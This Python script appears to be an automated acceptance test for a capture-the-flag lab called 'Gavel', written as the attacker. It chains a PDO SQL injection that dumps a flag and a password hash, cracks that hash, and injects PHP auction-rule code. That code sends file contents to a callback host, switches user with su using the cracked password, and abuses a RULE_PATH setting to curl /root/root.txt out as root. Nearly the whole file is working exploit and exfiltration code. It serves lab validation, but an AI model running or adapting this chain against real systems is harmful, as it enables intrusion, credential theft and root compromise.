#!/usr/bin/env python3
"""Independent network attacker for the Gavel four-Flag acceptance."""
try:
    import crypt as _crypt_module
    def verify_password(candidate, password_hash):
        return _crypt_module.crypt(candidate, password_hash) == password_hash
except ImportError:
    # Python 3.13 removed crypt; libcrypt remains available in Debian slim images.
    import ctypes
    _libcrypt = ctypes.CDLL("libcrypt.so.1")
    _libcrypt.crypt.argtypes = [ctypes.c_char_p, ctypes.c_char_p]
    _libcrypt.crypt.restype = ctypes.c_char_p
    def verify_password(candidate, password_hash):
        result = _libcrypt.crypt(candidate.encode(), password_hash.encode())
        return bool(result) and result.decode() == password_hash
import html
import http.server
import json
import os
import re
import threading
import time
import urllib.parse
import urllib.request
import urllib.error
import http.cookiejar

EXPECTED = {
    "flag01": os.environ["EXPECTED_FLAG01"],
    "web": os.environ["EXPECTED_WEB_FLAG"],
    "user": os.environ["EXPECTED_USER_FLAG"],
    "root": os.environ["EXPECTED_ROOT_FLAG"],
}
TARGET = os.environ.get("TARGET_URL", "http://gavel-target")
CALLBACK = "http://gavel-attacker:8000/cb"
received = {}

class Callback(http.server.BaseHTTPRequestHandler):
    def do_GET(self):
        values = urllib.parse.parse_qs(urllib.parse.urlsplit(self.path).query)
        if "flag" in values:
            received[values["flag"][0].strip()] = True
        self.send_response(200)
        self.end_headers()
        self.wfile.write(b"ok")
    def log_message(self, *_):
        pass

server = http.server.ThreadingHTTPServer(("0.0.0.0", 8000), Callback)
threading.Thread(target=server.serve_forever, daemon=True).start()
time.sleep(0.2)

jar = http.cookiejar.CookieJar()
opener = urllib.request.build_opener(urllib.request.HTTPCookieProcessor(jar))

def request(path, data=None):
    url = TARGET + path
    payload = urllib.parse.urlencode(data).encode() if data is not None else None
    req = urllib.request.Request(url, data=payload, headers={"User-Agent": "Gavel-Acceptance/1.0"})
    try:
        with opener.open(req, timeout=20) as response:
            return response.read().decode("utf-8", "replace")
    except urllib.error.HTTPError as exc:
        body = exc.read().decode("utf-8", "replace")
        raise RuntimeError(f"HTTP {exc.code} for {path}: {body[:500]}") from exc

def assert_callback(key):
    expected = EXPECTED[key]
    for _ in range(50):
        if expected in received:
            print(f"PASS: exact {key} Flag callback", flush=True)
            return
        time.sleep(0.2)
    raise RuntimeError(f"Did not receive {key} Flag callback; received keys={list(received)}")

def table_values(page):
    return [html.unescape(x) for x in re.findall(r"<td>(.*?)</td>", page, re.S)]

def sqli(expression):
    tick = chr(96)
    params = {
        "sort": r"\?;-- -",
        "user_id": "x" + tick + " FROM (" + expression + ")y;-- -",
    }
    # Use POST, matching the original inventory form and source writeups.
    return request("/inventory.php", params)

def login(username, password):
    page = request("/login.php", {"username": username, "password": password})
    if "Invalid username or password" in page:
        raise RuntimeError(f"Login failed for {username}")

def set_rule(rule):
    request("/admin.php", {"auction_id": "1", "rule": rule, "message": "Rule accepted"})

def bid(amount):
    response = request("/includes/bid_handler.php", {"auction_id": "1", "bid_amount": str(amount)})
    try:
        result = json.loads(response)
    except json.JSONDecodeError as exc:
        raise RuntimeError(f"Bid endpoint returned non-JSON: {response[:500]}") from exc
    if not result.get("success"):
        raise RuntimeError(f"Bid {amount} failed: {result}")

git_head = request("/.git/HEAD")
git_config = request("/.git/config")
if not git_head.strip().startswith("ref: refs/heads/master"):
    raise RuntimeError(f"Unexpected exposed Git HEAD: {git_head!r}")
if "gavel@trytopwn.invalid" not in git_config:
    raise RuntimeError("Exposed Git config did not match the source snapshot")
print("PASS: public .git metadata exposes the application source history", flush=True)

print("[1/4] Register and authenticate a normal user", flush=True)
request("/register.php", {"username": "student", "password": "student-pass-2026"})
login("student", "student-pass-2026")

# Expired auctions must not appear as live or accept a stale bid.
for path in ("/", "/bidding.php"):
    page = request(path)
    if "One-Way Portal Key" in page:
        raise RuntimeError("expired auction is still shown in live listings")
expired_detail = request("/auction.php?id=3")
if "CLOSED" not in expired_detail and "Auction has ended" not in expired_detail:
    raise RuntimeError("expired auction detail does not show its closed state")
expired_bid = json.loads(request("/includes/bid_handler.php", {
    "auction_id": "3", "bid_amount": "10000"
}))
if expired_bid.get("success") or "ended" not in expired_bid.get("message", "").lower():
    raise RuntimeError("expired auction accepted a stale bid")
print("PASS: expired auction hidden, closed detail state and bid rejection", flush=True)

# Validate normal user-facing auction behavior on a different item so this
# cannot alter the original Flag extraction and rule-execution target (item 1).
empty_inventory = request("/inventory.php")
if "Your inventory is empty." not in empty_inventory:
    raise RuntimeError("New player inventory empty state is not displayed")
bidding_screen = request("/bidding.php")
if 'class="bid-form"' not in bidding_screen or "Submitting bid..." not in bidding_screen:
    raise RuntimeError("Normal bidding form has no asynchronous user feedback")
ordinary_bid = json.loads(request("/includes/bid_handler.php", {
    "auction_id": "2", "bid_amount": "255"
}))
if not ordinary_bid.get("success"):
    raise RuntimeError(f"Normal bid did not pass the actual auction rule: {ordinary_bid}")
updated_screen = request("/bidding.php")
if 'class="current-price">255</strong>' not in updated_screen:
    raise RuntimeError("Updated real auction price is missing from the bidding page")
print("PASS: ordinary bid updates real MySQL auction and rendered price", flush=True)

print("[1/4] Extract Flag 01 through the PDO sort/user_id injection", flush=True)
tick = chr(96)
flag_expr = "SELECT flag AS " + tick + "'x" + tick + " FROM challenge_secrets WHERE name=0x696e76656e746f72795f6175646974"
page = sqli(flag_expr)
values = table_values(page)
flag01 = next((v for v in values if v.startswith("TTP{")), None)
if flag01 != EXPECTED["flag01"]:
    raise RuntimeError(f"SQLi returned unexpected Flag 01: {values!r}; page={page[:1200]!r}")
print("PASS: Flag 01 extracted from challenge_secrets over HTTP", flush=True)

print("[2/4] Extract auctioneer hash and recover the lab credential", flush=True)
user_expr = "SELECT concat(username,0x3a,password) AS " + tick + "'x" + tick + " FROM users WHERE username=0x61756374696f6e656572"
page = sqli(user_expr)
values = table_values(page)
row = next((v for v in values if v.startswith("auctioneer:")), None)
if not row:
    raise RuntimeError(f"Could not extract auctioneer record: {values!r}; page={page[:1200]!r}")
password_hash = row.split(":", 1)[1]
password = next((candidate for candidate in ("password", "auctioneer", "midnight1", "letmein")
                 if verify_password(candidate, password_hash)), None)
if password != "midnight1":
    raise RuntimeError(f"Could not recover auctioneer password from extracted hash {password_hash!r}")

# The account is valid for local su, but sshd explicitly denies remote login.
# Test this from the independent attacker rather than only grepping sshd_config.
import socket
import subprocess
with socket.create_connection(("gavel-target", 22), timeout=5):
    pass
ssh_env = dict(os.environ, SSHPASS=password)
ssh_attempt = subprocess.run(
    [
        "sshpass", "-e", "ssh",
        "-o", "StrictHostKeyChecking=no",
        "-o", "UserKnownHostsFile=/dev/null",
        "-o", "PreferredAuthentications=password",
        "-o", "PubkeyAuthentication=no",
        "-o", "NumberOfPasswordPrompts=1",
        "-o", "ConnectTimeout=5",
        "auctioneer@gavel-target", "id -un",
    ],
    env=ssh_env, text=True, capture_output=True, timeout=10,
)
if ssh_attempt.returncode == 0 or "Permission denied" not in ssh_attempt.stderr:
    raise RuntimeError(
        "sshd did not reject the valid auctioneer password as required: "
        f"rc={ssh_attempt.returncode}, stderr={ssh_attempt.stderr!r}"
    )
print("PASS: sshd rejects auctioneer despite valid password; local su remains the intended transition", flush=True)

login("auctioneer", password)
auctioneer_inventory = request("/inventory.php")
if not ("Haunted Quill" in auctioneer_inventory and
        "Goblet of Slight Insight" in auctioneer_inventory and
        "<th>Quantity</th>" in auctioneer_inventory):
    raise RuntimeError("Populated auctioneer inventory not displayed correctly")
print("PASS: normal inventory listing reads genuine MySQL item records", flush=True)


print("[2/4] Trigger the real Runkit rule through a bid and read Flag 02 as www-data", flush=True)
rule = "$f=trim(file_get_contents('/opt/gavel/flags/web.txt')); file_get_contents('" + CALLBACK + "?flag='.urlencode($f)); return true;"
set_rule(rule)
bid(101)
assert_callback("web")

print("[3/4] Use a PTY-backed su transition and read auctioneer's Flag 03", flush=True)
user_rule = (
    '$o=shell_exec("(sleep 1; echo \'midnight1\') | script -qec \'su -s /bin/sh auctioneer -c \\"cat /home/auctioneer/user.txt\\"\' /dev/null");'
    'preg_match(\'/TTP\\{[a-z2-7]{16}\\}/\', $o, $m);'
    'if(isset($m[0])) file_get_contents(\'' + CALLBACK + '?flag=\'.urlencode($m[0]));'
    'return true;'
)
set_rule(user_rule)
bid(102)
assert_callback("user")

print("[4/4] Submit YAML via native gavel-util and exploit gaveld RULE_PATH as root", flush=True)
root_rule = (
    '$ini="engine=On\\nopen_basedir=\\ndisable_functions=\\n";'
    "file_put_contents('/dev/shm/gavel.ini',$ini);"
    '$yaml="name: Root Proof\\ndescription: Verify privileged rule\\nimage: https://example.invalid/root.png\\nprice: 10000\\nrule_msg: accepted\\nrule: |\\n  system(\'curl -fsS -G --data-urlencode flag@/root/root.txt ' + CALLBACK + '\');\\n  return true;\\n";'
    "file_put_contents('/dev/shm/root.yaml',$yaml);"
    'shell_exec("(sleep 1; echo \'midnight1\') | script -qec \'su -s /bin/sh auctioneer -c \\"RULE_PATH=/dev/shm/gavel.ini /usr/local/bin/gavel-util submit /dev/shm/root.yaml\\"\' /dev/null");'
    "return true;"
)
set_rule(root_rule)
bid(103)
assert_callback("root")

for key in ("web", "user", "root"):
    if EXPECTED[key] not in received:
        raise RuntimeError(f"Flag callback missing: {key}")
print("PASS: Gavel SQLi -> Runkit www-data -> su auctioneer -> native gaveld RULE_PATH root; all four exact Flags verified", flush=True)
server.shutdown()
